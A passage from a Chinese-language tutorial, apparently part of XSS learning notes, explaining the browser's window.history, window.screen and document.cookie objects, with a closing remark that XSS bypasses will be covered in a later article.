  - **历史对象（History）**：`window.history`用于操作浏览器的历史记录。例如，`window.history.back()`可以让浏览器返回上一个访问的页面，`window.history.forward()`则可以前进到下一个页面。它还可以用于在一定程度上控制历史记录的添加和替换，不过这种操作相对复杂，且可能会影响用户的浏览体验。
  - **屏幕对象（Screen）**：`window.screen`提供了关于用户屏幕的信息，如屏幕的宽度（`window.screen.width`）、高度（`window.screen.height`）、色彩深度等。这些信息在设计响应式网页或者根据屏幕大小进行布局调整时非常有用。
- 在 JavaScript 的 Web 开发环境中，`document`代表整个 HTML 文档，它是一个复杂的对象，包含了许多属性和方法用于操作网页内容。如`document.cookie`是其中一个属性，专门用于处理和网页相关的 Cookie。
- 从对象层次结构来讲，它处于`window.document`这个层次，`window`是浏览器环境中的全局对象，而`document`是`window`对象下用于表示文档的子对象。通过`document.cookie`可以访问和修改当前网页相关的 Cookie 信息，这些 Cookie 信息存储在浏览器端，与当前网站域名相关联。~还有好多对其他的解释以及xss中常见的绕过，后续会单出文章解释~
